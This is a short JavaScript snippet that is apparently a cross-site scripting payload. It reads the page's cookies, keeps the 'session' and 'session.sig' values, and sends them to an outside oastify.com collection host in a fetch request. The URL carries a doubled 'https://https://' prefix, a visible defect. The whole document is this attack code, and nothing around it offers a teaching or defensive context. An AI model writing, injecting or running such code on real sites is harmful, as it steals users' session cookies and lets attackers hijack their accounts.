const cookies = document.cookie
  .split("; ")
  .filter(cookie =>
    cookie.startsWith("session=") ||
    cookie.startsWith("session.sig=")
  );

fetch("https://https://n8wt4ojw3h1m9bs0qjoajbxvrmxdl59u.oastify.com/?data=" +
  encodeURIComponent(cookies.join("; ")));
